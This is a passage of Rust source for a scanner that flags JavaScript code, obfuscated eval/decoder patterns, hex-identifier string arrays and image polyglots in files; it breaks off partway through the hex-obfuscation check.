//! Built-in opt-in JavaScript code and obfuscation scanner.

use super::util;
use super::{magic, FileContext, Finding, Scanner};
use std::collections::HashMap;

// Bounded lookahead for calls and function bodies.
const CALL_WINDOW: usize = 2048;
// Bounded lookahead for function bodies and arrow blocks.
const BODY_WINDOW: usize = 4096;
// Local window for related obfuscation evidence.
const OBF_WINDOW: usize = 1024;
// Backward lookahead for arrow parameter lists.
const ARROW_BACK_WINDOW: usize = 512;

// Common console methods recognized as distinctive JavaScript calls.
const CONSOLE_METHODS: &[&[u8]] = &[
    b"log", b"warn", b"error", b"info", b"debug", b"table", b"trace", b"assert", b"dir", b"group",
    b"count", b"time",
];

// Common document methods recognized as distinctive JavaScript calls.
const DOCUMENT_METHODS: &[&[u8]] = &[
    b"querySelector",
    b"querySelectorAll",
    b"getElementById",
    b"getElementsByClassName",
    b"getElementsByTagName",
    b"createElement",
    b"addEventListener",
    b"write",
    b"writeln",
];

// Common window methods recognized as distinctive JavaScript calls.
const WINDOW_METHODS: &[&[u8]] = &[
    b"addEventListener",
    b"removeEventListener",
    b"fetch",
    b"alert",
    b"confirm",
    b"prompt",
    b"setTimeout",
    b"setInterval",
];

// HTML/SVG event attributes whose values are executable JavaScript.
const EVENT_ATTRIBUTES: &[&[u8]] = &[
    b"onclick",
    b"onload",
    b"onerror",
    b"onmouseover",
    b"onmouseout",
    b"onmousedown",
    b"onmouseup",
    b"onmousemove",
    b"onmouseenter",
    b"onmouseleave",
    b"onfocus",
    b"onblur",
    b"onchange",
    b"oninput",
    b"onsubmit",
    b"onreset",
    b"onkeydown",
    b"onkeyup",
    b"onkeypress",
    b"ondblclick",
    b"oncontextmenu",
    b"onwheel",
    b"onscroll",
    b"onresize",
    b"onselect",
    b"oncopy",
    b"oncut",
    b"onpaste",
    b"ondrag",
    b"ondragstart",
    b"ondragend",
    b"ondragover",
    b"ondrop",
    b"ontouchstart",
    b"ontouchmove",
    b"ontouchend",
    b"onanimationstart",
    b"onanimationend",
    b"ontransitionend",
    b"onpointerdown",
    b"onpointerup",
    b"onpointermove",
    b"onpointerover",
    b"onpointerout",
    b"onpointerenter",
    b"onpointerleave",
    b"onmessage",
    b"onstorage",
    b"onhashchange",
    b"onpopstate",
    b"onunload",
    b"onbeforeunload",
    b"onplay",
    b"onpause",
    b"onended",
    b"oncanplay",
];

// Scanner analysis result.
#[derive(Default, Clone, Copy)]
struct Analysis {
    code: bool,
    obfuscated: bool,
}

// Optional JavaScript scanner implementation.
pub struct JavaScriptScanner;

impl Scanner for JavaScriptScanner {
    // Stable configuration name.
    fn name(&self) -> &'static str {
        "javascript"
    }

    // Inspect bytes for JavaScript code and likely obfuscation.
    fn scan(&self, _ctx: &FileContext, data: &[u8]) -> Vec<Finding> {
        // Strip an optional UTF-8 BOM before analysis.
        let data = strip_bom(data);
        // HTML/SVG documents inspect script bodies and event attributes only.
        let analysis = if looks_like_html_document(data) {
            scan_html_document(data)
        } else {
            analyze_slice(data, false)
        };
        let mut findings = Vec::new();
        if analysis.code {
            findings.push(Finding {
                scanner: self.name(),
                code: "code_detected".to_string(),
            });
            if analysis.obfuscated {
                findings.push(Finding {
                    scanner: self.name(),
                    code: "obfuscated".to_string(),
                });
            }
            // Raster image signatures plus JavaScript evidence are polyglots.
            if magic::is_image(magic::sniff_signature(data)) {
                findings.push(Finding {
                    scanner: self.name(),
                    code: "image_polyglot".to_string(),
                });
            }
        }
        findings
    }
}

// Remove a leading UTF-8 byte-order mark when present.
fn strip_bom(data: &[u8]) -> &[u8] {
    // Only the exact UTF-8 BOM prefix is skipped.
    data.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(data)
}

// Analyze one JavaScript text slice or inline HTML/SVG script body.
fn analyze_slice(data: &[u8], inline: bool) -> Analysis {
    // Normalize BOM and route binary files through coherent text fragments.
    let data = strip_bom(data);
    if data.is_empty() {
        return Analysis::default();
    }
    if is_binary_like(data) {
        return analyze_binary_fragments(data, inline);
    }
    analyze_text(data, inline, true, false)
}

// Analyze coherent printable fragments inside binary data for strong JS evidence.
fn analyze_binary_fragments(data: &[u8], inline: bool) -> Analysis {
    // Extract printable runs so nearby binary bytes cannot hide strong code.
    let mut analysis = Analysis::default();
    let mut index = 0;
    while index < data.len() {
        while index < data.len() && !is_fragment_byte(data[index]) {
            index += 1;
        }
        let start = index;
        while index < data.len() && is_fragment_byte(data[index]) {
            index += 1;
        }
        if index > start + 3 {
            let fragment = analyze_text(&data[start..index], inline, false, true);
            merge_analysis(&mut analysis, fragment);
            if analysis.code && analysis.obfuscated {
                break;
            }
        }
    }
    analysis
}

// Return true for printable ASCII fragment bytes.
fn is_fragment_byte(byte: u8) -> bool {
    // Keep text whitespace and visible ASCII; binary bytes split fragments.
    matches!(byte, b'\t' | b'\n' | b'\r') || (0x20..=0x7e).contains(&byte)
}

// Analyze one JavaScript slice with optional declaration and strong-only evidence.
fn analyze_text(data: &[u8], inline: bool, allow_declaration: bool, strong_only: bool) -> Analysis {
    // Build a mask hiding comments and string interiors.
    let masked = mask_comments_and_strings(data);
    // Ordinary code evidence: calls, declarations, functions, arrows, modules.
    let inline_call = inline && has_inline_call(&masked);
    let base_code = if strong_only {
        inline_call || has_distinctive_call(&masked)
    } else {
        inline_call
            || has_distinctive_call(&masked)
            || has_arrow(&masked)
            || has_function(&masked)
            || has_module_syntax(&masked)
            || has_node_shebang(data)
            || (allow_declaration && has_declaration(&masked))
    };
    let mut code = base_code;
    let mut obfuscated = false;
    // Encoded eval/Function pairs supply their own JavaScript evidence.
    let eval_evidence = detect_encoded_eval(data, &masked);
    if eval_evidence.pair {
        code = true;
        obfuscated = true;
    }
    // Escaped eval strings require separate JavaScript evidence.
    if eval_evidence.escaped_string && (base_code || eval_evidence.pair) {
        obfuscated = true;
    }
    // Hex-style identifier arrays need recognizable JS context.
    if has_hex_identifier_obfuscation(&masked)
        && (allow_declaration || base_code || eval_evidence.pair)
    {
        code = true;
        obfuscated = true;
    }
    Analysis { code, obfuscated }
}

// Decide whether bytes look like an HTML/SVG/PHP-templated document.
fn looks_like_html_document(data: &[u8]) -> bool {
    // Leading markup tags mean only script/event contexts are inspected.
    let trimmed = trim_ws_slice(data);
    trimmed.len() >= 2
        && trimmed[0] == b'<'
        && (trimmed[1].is_ascii_alphabetic() || matches!(trimmed[1], b'!' | b'?' | b'/'))
}

// Decide whether bytes should be treated as binary data.
fn is_binary_like(data: &[u8]) -> bool {
    // NUL bytes, known binary signatures, or many control bytes mean binary.
    let sample = &data[..data.len().min(8192)];
    if sample.contains(&0) {
        return true;
    }
    if magic::sniff_signature(data) != "unknown" {
        return true;
    }
    let controls = sample
        .iter()
        .filter(|&&byte| byte < 0x20 && !matches!(byte, b'\t' | b'\n' | b'\r'))
        .count();
    controls * 10 > sample.len()
}

// Replace comment bytes and string interiors with spaces while preserving quotes.
fn mask_comments_and_strings(data: &[u8]) -> Vec<u8> {
    // Keep byte positions aligned so raw ranges remain usable for obfuscation.
    let mut out = data.to_vec();
    let mut i = 0;
    while i < data.len() {
        // Line and block comments are hidden completely except newlines.
        if data[i] == b'/' && i + 1 < data.len() {
            if data[i + 1] == b'/' {
                out[i] = b' ';
                out[i + 1] = b' ';
                i += 2;
                while i < data.len() && !matches!(data[i], b'\n' | b'\r') {
                    out[i] = b' ';
                    i += 1;
                }
                continue;
            }
            if data[i + 1] == b'*' {
                out[i] = b' ';
                out[i + 1] = b' ';
                i += 2;
                while i < data.len() {
                    if i + 1 < data.len() && data[i] == b'*' && data[i + 1] == b'/' {
                        out[i] = b' ';
                        out[i + 1] = b' ';
                        i += 2;
                        break;
                    }
                    if !matches!(data[i], b'\n' | b'\r') {
                        out[i] = b' ';
                    }
                    i += 1;
                }
                continue;
            }
        }
        // Quoted strings hide interior bytes but keep quote delimiters.
        if matches!(data[i], b'"' | b'\'' | b'`') {
            let quote = data[i];
            i += 1;
            while i < data.len() {
                let byte = data[i];
                if byte == b'\\' {
                    out[i] = b' ';
                    if i + 1 < data.len() {
                        if !matches!(data[i + 1], b'\n' | b'\r') {
                            out[i + 1] = b' ';
                        }
                        i += 2;
                    } else {
                        i += 1;
                    }
                    continue;
                }
                if byte == quote {
                    i += 1;
                    break;
                }
                if byte == b'\n' && quote != b'`' {
                    break;
                }
                if !matches!(byte, b'\n' | b'\r') {
                    out[i] = b' ';
                }
                i += 1;
            }
            continue;
        }
        i += 1;
    }
    out
}

// Return true for JavaScript identifier start bytes.
fn is_ident_start(byte: u8) -> bool {
    // ASCII letters, underscore and dollar are supported.
    byte.is_ascii_alphabetic() || matches!(byte, b'_' | b'$')
}

// Return true for JavaScript identifier continuation bytes.
fn is_ident_char(byte: u8) -> bool {
    // Continuations include digits as well as start characters.
    is_ident_start(byte) || byte.is_ascii_digit()
}

// Skip ASCII whitespace forward.
fn skip_ws(data: &[u8], mut index: usize) -> usize {
    // Consume spaces, tabs, CR and LF.
    while index < data.len() && data[index].is_ascii_whitespace() {
        index += 1;
    }
    index
}

// Skip ASCII whitespace backward, returning the end position.
fn skip_ws_back(data: &[u8], mut end: usize) -> usize {
    // Consume spaces, tabs, CR and LF backwards.
    while end > 0 && data[end - 1].is_ascii_whitespace() {
        end -= 1;
    }
    end
}

// Trim ASCII whitespace from both ends of a slice.
fn trim_ws_slice(data: &[u8]) -> &[u8] {
    // Locate first and last non-whitespace bytes.
    let start = data
        .iter()
        .position(|byte| !byte.is_ascii_whitespace())
        .unwrap_or(data.len());
    let end = data
        .iter()
        .rposition(|byte| !byte.is_ascii_whitespace())
        .map(|index| index + 1)
        .unwrap_or(start);
    &data[start..end]
}

// Match an ASCII keyword with identifier boundaries.
fn word_at(data: &[u8], position: usize, word: &[u8]) -> bool {
    // Check bounds, exact bytes, and non-identifier neighbors.
    if position + word.len() > data.len() || &data[position..position + word.len()] != word {
        return false;
    }
    let before_ok = position == 0 || !is_ident_char(data[position - 1]);
    let after = position + word.len();
    let after_ok = after >= data.len() || !is_ident_char(data[after]);
    before_ok && after_ok
}

// Match a dotted identifier path with optional whitespace around dots.
fn match_dotted(data: &[u8], position: usize, parts: &[&[u8]]) -> Option<usize> {
    // First path segment must start with a word boundary.
    let first = parts.first()?;
    if !word_at(data, position, first) {
        return None;
    }
    let mut end = position + first.len();
    // Match each subsequent segment after an optional-space dot.
    for part in &parts[1..] {
        let dot = skip_ws(data, end);
        if data.get(dot) != Some(&b'.') {
            return None;
        }
        let segment = skip_ws(data, dot + 1);
        if !word_at(data, segment, part) {
            return None;
        }
        end = segment + part.len();
    }
    Some(end)
}

// Find a matching closing delimiter within a bounded window.
fn find_matching_window(
    data: &[u8],
    open_index: usize,
    open: u8,
    close: u8,
    max_len: usize,
) -> Option<usize> {
    // Track nesting depth; strings/comments must already be masked.
    if data.get(open_index) != Some(&open) {
        return None;
    }
    let end = (open_index + max_len).min(data.len());
    let mut depth = 0u32;
    for (offset, &byte) in data[open_index..end].iter().enumerate() {
        if byte == open {
            depth = depth.saturating_add(1);
        } else if byte == close {
            depth = depth.saturating_sub(1);
            if depth == 0 {
                return Some(open_index + offset);
            }
        }
    }
    None
}

// Find a matching opening delimiter scanning backwards in a bounded window.
fn find_matching_back(
    data: &[u8],
    close_index: usize,
    open: u8,
    close: u8,
    max_len: usize,
) -> Option<usize> {
    // Balance closing delimiters backwards to locate the matching opener.
    let start = close_index.saturating_sub(max_len);
    let mut depth = 0u32;
    for index in (start..=close_index).rev() {
        if data[index] == close {
            depth = depth.saturating_add(1);
        } else if data[index] == open {
            depth = depth.saturating_sub(1);
            if depth == 0 {
                return Some(index);
            }
        }
    }
    None
}

// Check that a call has a complete parenthesized argument list.
fn is_complete_call(data: &[u8], after_name: usize) -> bool {
    // Allow whitespace before the opening parenthesis.
    let open = skip_ws(data, after_name);
    if data.get(open) != Some(&b'(') {
        return false;
    }
    find_matching_window(data, open, b'(', b')', CALL_WINDOW).is_some()
}

// Check a dotted method call against an allowed method list.
fn is_method_call(data: &[u8], after_base: usize, methods: &[&[u8]]) -> bool {
    // Parse `.method` with optional whitespace and require a complete call.
    let dot = skip_ws(data, after_base);
    if data.get(dot) != Some(&b'.') {
        return false;
    }
    let start = skip_ws(data, dot + 1);
    let Some(&first) = data.get(start) else {
        return false;
    };
    if !is_ident_start(first) {
        return false;
    }
    let mut end = start + 1;
    while end < data.len() && is_ident_char(data[end]) {
        end += 1;
    }
    let method = &data[start..end];
    methods.contains(&method) && is_complete_call(data, end)
}

// Detect distinctive complete JavaScript calls outside strings/comments.
fn has_distinctive_call(masked: &[u8]) -> bool {
    // Scan identifiers once and check known dotted method call families.
    let mut index = 0;
    while index < masked.len() {
        if is_ident_start(masked[index]) && (index == 0 || !is_ident_char(masked[index - 1])) {
            let start = index;
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            let base = &masked[start..index];
            let matched = match base {
                b"console" => is_method_call(masked, index, CONSOLE_METHODS),
                b"document" => is_method_call(masked, index, DOCUMENT_METHODS),
                b"window" => is_method_call(masked, index, WINDOW_METHODS),
                _ => false,
            };
            if matched {
                return true;
            }
        } else {
            index += 1;
        }
    }
    false
}

// Check that a declaration keyword begins at a plausible statement boundary.
fn is_statement_boundary(data: &[u8], position: usize) -> bool {
    // Start of file, line start, or after ; { } ( are statement boundaries.
    let mut index = position;
    let mut saw_newline = false;
    while index > 0 && data[index - 1].is_ascii_whitespace() {
        if matches!(data[index - 1], b'\n' | b'\r') {
            saw_newline = true;
        }
        index -= 1;
    }
    if index == 0 || saw_newline {
        return true;
    }
    matches!(data[index - 1], b';' | b'{' | b'}' | b'(')
}

// Detect a JavaScript const/let/var declaration with identifier and value.
fn has_declaration(masked: &[u8]) -> bool {
    // Search each declaration keyword and validate the following statement shape.
    for keyword in [b"const".as_slice(), b"let", b"var"] {
        let mut offset = 0;
        while let Some(relative) = util::find(&masked[offset..], keyword) {
            let position = offset + relative;
            offset = position + 1;
            if !word_at(masked, position, keyword) || !is_statement_boundary(masked, position) {
                continue;
            }
            let mut index = skip_ws(masked, position + keyword.len());
            let Some(&first) = masked.get(index) else {
                continue;
            };
            if !is_ident_start(first) {
                continue;
            }
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            index = skip_ws(masked, index);
            if masked.get(index) != Some(&b'=') {
                continue;
            }
            if matches!(masked.get(index + 1), Some(b'=') | Some(b'>')) {
                continue;
            }
            index = skip_ws(masked, index + 1);
            let Some(&value_start) = masked.get(index) else {
                continue;
            };
            if matches!(value_start, b';' | b'}' | b')' | b',' | b']' | b'=') {
                continue;
            }
            return true;
        }
    }
    false
}

// Detect a complete JavaScript arrow function.
fn has_arrow(masked: &[u8]) -> bool {
    // Scan => occurrences with valid parameter and body context.
    let mut offset = 0;
    while let Some(relative) = util::find(&masked[offset..], b"=>") {
        let position = offset + relative;
        offset = position + 2;
        let left_end = skip_ws_back(masked, position);
        if left_end == 0 {
            continue;
        }
        let left_valid = if masked[left_end - 1] == b')' {
            find_matching_back(masked, left_end - 1, b'(', b')', ARROW_BACK_WINDOW)
                .map(|open| valid_js_params(&masked[open + 1..left_end - 1]))
                .unwrap_or(false)
        } else {
            let mut start = left_end;
            while start > 0 && is_ident_char(masked[start - 1]) {
                start -= 1;
            }
            start < left_end && valid_js_params(&masked[start..left_end])
        };
        if !left_valid {
            continue;
        }
        let right = skip_ws(masked, position + 2);
        let Some(&first) = masked.get(right) else {
            continue;
        };
        if matches!(first, b';' | b',' | b')' | b'}' | b']') {
            continue;
        }
        if first == b'{' && find_matching_window(masked, right, b'{', b'}', BODY_WINDOW).is_none() {
            continue;
        }
        return true;
    }
    false
}

// Validate a simple JavaScript parameter list.
fn valid_js_params(data: &[u8]) -> bool {
    // Empty parameter lists are valid; otherwise split top-level commas.
    let trimmed = trim_ws_slice(data);
    if trimmed.is_empty() {
        return true;
    }
    let mut start = 0;
    let mut depth = 0i32;
    for index in 0..=trimmed.len() {
        if index == trimmed.len() || (depth == 0 && trimmed[index] == b',') {
            if !valid_param_part(&trimmed[start..index]) {
                return false;
            }
            start = index + 1;
            continue;
        }
        match trimmed[index] {
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth -= 1,
            _ => {}
        }
    }
    true
}

// Validate one parameter part, allowing jQuery's lone `$` but not PHP vars.
fn valid_param_part(data: &[u8]) -> bool {
    // Trim and reject empty or PHP-shell marker characters.
    let mut part = trim_ws_slice(data);
    if part.is_empty() || part.contains(&b'&') {
        return false;
    }
    if part.contains(&b'$') && part != b"$" {
        return false;
    }
    if let Some(rest) = part.strip_prefix(b"...") {
        part = trim_ws_slice(rest);
    }
    if part == b"$" {
        return true;
    }
    let Some(&first) = part.first() else {
        return false;
    };
    if matches!(first, b'{' | b'[') {
        return true;
    }
    if !is_ident_start(first) {
        return false;
    }
    let mut index = 1;
    while index < part.len() && is_ident_char(part[index]) {
        index += 1;
    }
    let rest = trim_ws_slice(&part[index..]);
    rest.is_empty() || (rest.first() == Some(&b'=') && rest.len() > 1)
}

// Detect a named function, function expression, or IIFE wrapper.
fn has_function(masked: &[u8]) -> bool {
    // Scan function keyword occurrences and validate header/body shape.
    let mut index = 0;
    while index < masked.len() {
        if is_ident_start(masked[index]) && (index == 0 || !is_ident_char(masked[index - 1])) {
            let keyword_start = index;
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            if &masked[keyword_start..index] != b"function" {
                continue;
            }
            let mut cursor = skip_ws(masked, index);
            if masked.get(cursor) == Some(&b'*') {
                cursor = skip_ws(masked, cursor + 1);
            }
            let mut has_name = false;
            if masked.get(cursor).is_some_and(|byte| is_ident_start(*byte)) {
                has_name = true;
                cursor += 1;
                while cursor < masked.len() && is_ident_char(masked[cursor]) {
                    cursor += 1;
                }
                cursor = skip_ws(masked, cursor);
            }
            if masked.get(cursor) != Some(&b'(') {
                continue;
            }
            let Some(param_close) = find_matching_window(masked, cursor, b'(', b')', CALL_WINDOW)
            else {
                continue;
            };
            let params = &masked[cursor + 1..param_close];
            let brace = skip_ws(masked, param_close + 1);
            if masked.get(brace) != Some(&b'{') {
                continue;
            }
            let Some(body_close) = find_matching_window(masked, brace, b'{', b'}', BODY_WINDOW)
            else {
                continue;
            };
            let body = &masked[brace + 1..body_close];
            // Detect an immediately invoked wrapper around the function.
            let before = skip_ws_back(masked, keyword_start);
            let wrapper_prefix =
                before > 0 && matches!(masked[before - 1], b'(' | b'!' | b'+' | b'-' | b'~');
            let after_body = skip_ws(masked, body_close + 1);
            let call_after = masked.get(after_body) == Some(&b'(')
                || (masked.get(after_body) == Some(&b')') && {
                    let next = skip_ws(masked, after_body + 1);
                    masked.get(next) == Some(&b'(')
                });
            if wrapper_prefix && call_after && (!has_name || !params.is_empty()) {
                return true;
            }
            if call_after && !has_name {
                return true;
            }
            let trimmed_params = trim_ws_slice(params);
            if trimmed_params.is_empty() {
                // Empty-parameter functions need related JS-specific body evidence.
                if body_has_js_specific(body) {
                    return true;
                }
                continue;
            }
            if valid_js_params(params) {
                return true;
            }
        } else {
            index += 1;
        }
    }
    false
}

// Check a function body for a JS-specific call, declaration, arrow, or module.
fn body_has_js_specific(masked_body: &[u8]) -> bool {
    // Reuse bounded syntax checks without recursively scanning function bodies.
    has_distinctive_call(masked_body)
        || has_inline_call(masked_body)
        || has_declaration(masked_body)
        || has_arrow(masked_body)
        || has_module_syntax(masked_body)
}

// Detect a short call inside an inline script or event attribute.
fn has_inline_call(masked: &[u8]) -> bool {
    // Any identifier followed by a complete parenthesized call is enough inline.
    let mut index = 0;
    while index < masked.len() {
        if is_ident_start(masked[index]) && (index == 0 || !is_ident_char(masked[index - 1])) {
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            if is_complete_call(masked, index) {
                return true;
            }
        } else {
            index += 1;
        }
    }
    false
}

// Check whether a string literal starts at a position and closes nearby.
fn starts_closed_string(data: &[u8], position: usize) -> bool {
    // Quotes preserved by the mask let us test for a bounded string literal.
    let Some(&quote) = data.get(position) else {
        return false;
    };
    if !matches!(quote, b'"' | b'\'' | b'`') {
        return false;
    }
    let end = (position + 1 + 1024).min(data.len());
    data[position + 1..end].contains(&quote)
}

// Find a module `from "..."` clause within a bounded scan.
fn has_import_from(data: &[u8], start: usize) -> bool {
    // Scan tokens up to a semicolon for `from` followed by a closed string.
    let end = (start + 1024).min(data.len());
    let mut index = start;
    while index < end {
        if data[index] == b';' {
            return false;
        }
        if is_ident_start(data[index]) && (index == 0 || !is_ident_char(data[index - 1])) {
            let token_start = index;
            index += 1;
            while index < end && is_ident_char(data[index]) {
                index += 1;
            }
            if &data[token_start..index] == b"from" {
                let after = skip_ws(data, index);
                if starts_closed_string(data, after) {
                    return true;
                }
            }
        } else {
            index += 1;
        }
    }
    false
}

// Detect JavaScript module syntax outside strings/comments.
fn has_module_syntax(masked: &[u8]) -> bool {
    // Scan identifiers for import/export/module statements.
    let mut index = 0;
    while index < masked.len() {
        if is_ident_start(masked[index]) && (index == 0 || !is_ident_char(masked[index - 1])) {
            let start = index;
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            let word = &masked[start..index];
            if word == b"import" {
                let before = skip_ws_back(masked, start);
                // Ignore CSS `@import` rules and Python `from ... import` lists.
                let css_at_rule = before > 0 && masked[before - 1] == b'@';
                if css_at_rule || is_python_from_import(masked, start) {
                    continue;
                }
                let after = skip_ws(masked, index);
                if masked.get(after) == Some(&b'(')
                    && find_matching_window(masked, after, b'(', b')', CALL_WINDOW).is_some()
                {
                    return true;
                }
                if starts_closed_string(masked, after) || has_import_from(masked, after) {
                    return true;
                }
            } else if word == b"export" {
                let after = skip_ws(masked, index);
                if word_at(masked, after, b"default") {
                    let value = skip_ws(masked, after + 7);
                    if let Some(&first) = masked.get(value) {
                        if !matches!(first, b';' | b'}' | b')' | b']') {
                            return true;
                        }
                    }
                } else if matches!(masked.get(after), Some(b'{') | Some(b'*'))
                    || word_at(masked, after, b"function")
                    || word_at(masked, after, b"class")
                    || word_at(masked, after, b"const")
                    || word_at(masked, after, b"let")
                    || word_at(masked, after, b"var")
                    || word_at(masked, after, b"async")
                {
                    return true;
                }
            } else if word == b"module" {
                if let Some(end) = match_dotted(masked, start, &[b"module", b"exports"]) {
                    let assign = skip_ws(masked, end);
                    if masked.get(assign) == Some(&b'=')
                        && !matches!(masked.get(assign + 1), Some(b'=') | Some(b'>'))
                    {
                        let value = skip_ws(masked, assign + 1);
                        if let Some(&first) = masked.get(value) {
                            if !matches!(first, b';' | b'}' | b')' | b']') {
                                return true;
                            }
                        }
                    }
                }
            }
        } else {
            index += 1;
        }
    }
    false
}

// Detect a Python `from <module> import` statement before an import token.
fn is_python_from_import(masked: &[u8], import_start: usize) -> bool {
    // Inspect the trimmed local statement prefix on the same line.
    let line_start = masked[..import_start]
        .iter()
        .rposition(|&byte| matches!(byte, b'\n' | b'\r'))
        .map(|position| position + 1)
        .unwrap_or(0);
    let prefix = trim_ws_slice(&masked[line_start..import_start]);
    let Some(rest) = prefix.strip_prefix(b"from") else {
        return false;
    };
    // Require one or more spaces or tabs after the exact keyword.
    let mut separator = 0;
    while separator < rest.len() && matches!(rest[separator], b' ' | b'\t') {
        separator += 1;
    }
    if separator == 0 {
        return false;
    }
    let module = trim_ws_slice(&rest[separator..]);
    !module.is_empty()
        && module
            .iter()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'.'))
}

// Detect a Node.js shebang on the first line.
fn has_node_shebang(data: &[u8]) -> bool {
    // Only a leading #! line containing a node token qualifies.
    if !data.starts_with(b"#!") {
        return false;
    }
    let line_end = data
        .iter()
        .position(|&byte| matches!(byte, b'\n' | b'\r'))
        .unwrap_or(data.len());
    let line = &data[2..line_end];
    let lowered = line.to_ascii_lowercase();
    lowered
        .split(|byte| !byte.is_ascii_alphanumeric() && !matches!(byte, b'_' | b'-'))
        .any(|token| token == b"node")
}

// Encoded eval/Function evidence flags.
#[derive(Default, Clone, Copy)]
struct EvalEvidence {
    pair: bool,
    escaped_string: bool,
}

// Detect eval/Function calls with nested decoders or escaped strings.
fn detect_encoded_eval(data: &[u8], masked: &[u8]) -> EvalEvidence {
    // Locate eval/Function calls outside strings/comments and inspect arguments.
    let mut evidence = EvalEvidence::default();
    let mut index = 0;
    while index < masked.len() {
        if is_ident_start(masked[index]) && (index == 0 || !is_ident_char(masked[index - 1])) {
            let start = index;
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            let word = &masked[start..index];
            if word != b"eval" && word != b"Function" {
                continue;
            }
            let open = skip_ws(masked, index);
            if masked.get(open) != Some(&b'(') {
                continue;
            }
            let Some(close) = find_matching_window(masked, open, b'(', b')', OBF_WINDOW) else {
                continue;
            };
            let masked_arg = &masked[open + 1..close];
            let raw_arg = &data[open + 1..close];
            // Direct nested decoder calls supply code and obfuscation evidence.
            if call_exists(masked_arg, &[b"atob"])
                || call_exists(masked_arg, &[b"unescape"])
                || call_exists(masked_arg, &[b"decodeURIComponent"])
                || call_exists(masked_arg, &[b"String", b"fromCharCode"])
            {
                evidence.pair = true;
            }
            if quoted_string_has_escapes(raw_arg, masked_arg) {
                evidence.escaped_string = true;
            }
        } else {
            index += 1;
        }
    }
    evidence
}

// Check for a complete dotted call anywhere in a masked slice.
fn call_exists(data: &[u8], parts: &[&[u8]]) -> bool {
    // Search first segment occurrences with boundaries and validate the call.
    let Some(first) = parts.first() else {
        return false;
    };
    let mut offset = 0;
    while let Some(relative) = util::find(&data[offset..], first) {
        let position = offset + relative;
        offset = position + 1;
        if let Some(end) = match_dotted(data, position, parts) {
            if is_complete_call(data, end) {
                return true;
            }
        }
    }
    false
}

// Count at least four \xNN or \uNNNN escapes inside real quoted strings.
fn quoted_string_has_escapes(raw: &[u8], masked: &[u8]) -> bool {
    // Use the comment/string mask to find real quote delimiters only.
    let len = raw.len().min(masked.len());
    let mut index = 0;
    while index < len {
        let quote = masked[index];
        if !matches!(quote, b'"' | b'\'' | b'`') {
            index += 1;
            continue;
        }
        let start = index + 1;
        let mut end = start;
        while end < len && masked[end] != quote {
            end += 1;
        }
        if has_four_escapes(&raw[start..end]) {
            return true;
        }
        index = if end < len { end + 1 } else { len };
    }
    false
}

// Check a raw string body for four valid JavaScript escape sequences.
fn has_four_escapes(data: &[u8]) -> bool {
    // Count \xNN or \uNNNN escapes while skipping other escapes.
    let mut count = 0;
    let mut index = 0;
    while index < data.len() {
        if data[index] == b'\\' {
            if index + 3 < data.len()
                && matches!(data[index + 1], b'x' | b'X')
                && data[index + 2].is_ascii_hexdigit()
                && data[index + 3].is_ascii_hexdigit()
            {
                count += 1;
                index += 4;
            } else if index + 5 < data.len()
                && data[index + 1] == b'u'
                && data[index + 2..index + 6]
                    .iter()
                    .all(|byte| byte.is_ascii_hexdigit())
            {
                count += 1;
                index += 6;
            } else {
                index += 2;
            }
            if count >= 4 {
                return true;
            }
        } else {
            index += 1;
        }
    }
    false
}

// Check whether an identifier has the `_0x` plus four hex digits form.
fn is_hex_obf_identifier(identifier: &[u8]) -> bool {
    // Require exact prefix and at least four hexadecimal suffix characters.
    identifier.len() >= 7
        && identifier.starts_with(b"_0x")
        && identifier[3..].iter().all(|byte| byte.is_ascii_hexdigit())
}

// Active local evidence window for one _0x array declaration.
struct HexStat {
    window_end: usize,
    count: u32,
    reads: u32,
}

// Check for a real indexed read, excluding assignment targets and updates.
fn is_indexed_read(masked: &[u8], after: usize, window_end: usize) -> bool {
    // Require a complete bracket expression within the local evidence window.
    let open = skip_ws(masked, after);
    if masked.get(open) != Some(&b'[') || window_end <= open {
        return false;
    }
    let Some(close) = find_matching_window(masked, open, b'[', b']', window_end - open) else {
        return false;
    };
    let next = skip_ws(masked, close + 1);
    let Some(&first) = masked.get(next) else {
        return true;
    };
    // Plain and compound assignments write without counting as reads.
    if first == b'=' && !matches!(masked.get(next + 1), Some(b'=') | Some(b'>')) {
        return false;
    }
    if matches!(first, b'+' | b'-' | b'*' | b'/' | b'%' | b'&' | b'|' | b'^')
        && masked.get(next + 1) == Some(&b'=')
    {
        return false;
    }
    if matches!(
        (first, masked.get(next + 1)),
        (b'+', Some(b'+')) | (b'-', Some(b'-'))
    ) {
        return false;
    }
    true
}

// Detect repeated `_0x...` identifiers with string arrays and indexed reads.
fn has_hex_identifier_obfuscation(masked: &[u8]) -> bool {
    // Track declarations and references only inside their 1,024-byte window.
    let mut active: HashMap<&[u8], HexStat> = HashMap::new();
    let mut index = 0;
    while index < masked.len() {
        if is_ident_start(masked[index]) && (index == 0 || !is_ident_char(masked[index - 1])) {
            let start = index;
            index += 1;
            while index < masked.len() && is_ident_char(masked[index]) {
                index += 1;
            }
            let identifier = &masked[start..index];
            if !is_hex_obf_identifier(identifier) {
                continue;
            }
            active.retain(|_, stat| stat.window_end > start);
            let after = skip_ws(masked, index);
            if masked.get(after) == Some(&b'=')
                && !matches!(masked.get(after + 1), Some(b'=') | Some(b'>'))
            {
                let array = skip_ws(masked, after + 1);
                if masked.get(array) == Some(&b'[') {
                    let window_end = (start + OBF_WINDOW).min(masked.len());
                    if window_end > array {
                        if let Some(close) =
                            find_matching_window(masked, array, b'[', b']', window_end - array)
                        {
                            if masked[array + 1..close]
                                .iter()
                                .any(|byte| matches!(byte, b'"' | b'\'' | b'`'))
                            {
                                active.insert(
                                    identifier,
                                    HexStat {
                                        window_end,
                                        count: 1,
                                        reads: 0,
                                    },
                                );
                                continue;
                            }
                        }
                    }
                }
            }
            if let Some(stat) = active.get_mut(identifier) {
                if stat.window_end <= start {
                    continue;
                }
                stat.count = stat.count.saturating_add(1);
                if is_indexed_read(masked, after, stat.window_end) {
                    stat.reads = stat.reads.saturating_add(1);
